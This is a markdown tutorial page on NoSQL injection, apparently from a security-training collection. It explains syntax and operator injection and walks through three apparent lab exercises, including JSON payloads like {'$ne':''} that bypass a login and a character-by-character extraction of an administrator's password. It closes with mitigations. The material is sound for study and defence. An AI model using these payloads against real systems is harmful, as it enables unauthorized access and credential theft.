[Home](../README.md) / [All topics](README.md) / Injection

# NoSQL injection

> **In plain words:** SQL injection's cousin for databases such as MongoDB.

"We don't use SQL, so we're safe!" Famous last words. The database speaks a different language, but it can still be tricked. Let's talk to it.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Syntax injection](#syntax-injection) · [Operator injection](#operator-injection) · [Labs](#labs) · [Mitigation](#mitigation)

<details>
<summary><b>Jump to a lab (3)</b></summary>

1. [Detecting NoSQL injection](#lab-detecting-nosql-injection)
2. [Operator injection to bypass a login](#lab-operator-injection-to-bypass-a-login)
3. [Extracting data](#lab-extracting-data)

</details>

## What it is

User input changes a query in a NoSQL database. There are two types.

## Impact

- Login bypass.
- Private data read or changed.
- Denial of service.
- Sometimes code running on the server.

## Syntax injection

You break the query's syntax and add your own.

1. Add `'` to a value. A syntax error suggests a flaw.
2. Compare a false and a true condition. Different results confirm it:

```text
Gifts' && 0 && 'x
Gifts' && 1 && 'x
```

3. Add a condition that is always true:

```text
Gifts'||'1'=='1
```

## Operator injection

You add a database operator to the query.

| Operator | Meaning |
|---|---|
| `$where` | Matches items that satisfy a JavaScript expression |
| `$ne` | Not equal to a value |
| `$in` | Equal to any value in a list |
| `$regex` | Matches a pattern |

## Labs

### Lab: Detecting NoSQL injection

**Goal:** Show products that are not released yet.

**Method:** Break the query with a quote, then make its condition always true.

**Steps**

1. Click a category and send the request to Repeater.
2. Add `'`. An error suggests that the input reaches the query.
3. Send a valid version, `Gifts'+'`. The error disappears.
4. Compare a false and a true condition, URL-encoded:

```text
Gifts' && 0 && 'x
Gifts' && 1 && 'x
```

5. Send the always-true version. All products appear:

```text
Gifts'||1||'
```

### Lab: Operator injection to bypass a login

**Goal:** Log in as the administrator.

**Method:** Instead of a password, send a rule: "anything that isn't empty".

**Steps**

1. Log in and send `POST /login` to Repeater. The body is JSON.
2. Change the username to `{"$ne":""}`. You are still logged in, so operators work.
3. Send this:

```json
{"username":{"$regex":"admin.*"},"password":{"$ne":""}}
```

4. Choose **Show response in browser**. You are the administrator.

### Lab: Extracting data

**Goal:** Find the administrator's password.

**Method:** The user lookup runs JavaScript, so you can ask it questions about the password.

**Steps**

1. Log in and find `GET /user/lookup?user=wiener`. Send it to Repeater.
2. Find the length. Change the number until the user details disappear:

```text
administrator' && this.password.length < 30 || 'a'=='b
```

3. In Intruder, mark the position and the letter:

```text
administrator' && this.password[0]=='a' || 'a'=='b
```

4. Use **Cluster bomb** with positions 0 to 7 and letters a to z.
5. The longer replies show the right letters. Put them in order and log in.

## Mitigation

- Accept only the expected type. A password must be text, never an object.
- Use the database library's safe query functions instead of joining text.
- Remove or reject keys that start with `$`.
- Turn off server-side JavaScript, such as `$where`, if you don't need it.
- Give the database account the least access it needs.

---

Previous: [SQLMap and SQL injection commands](09-sqlmap-and-sqli.md) | Next: [OS command injection](11-os-command-injection.md)
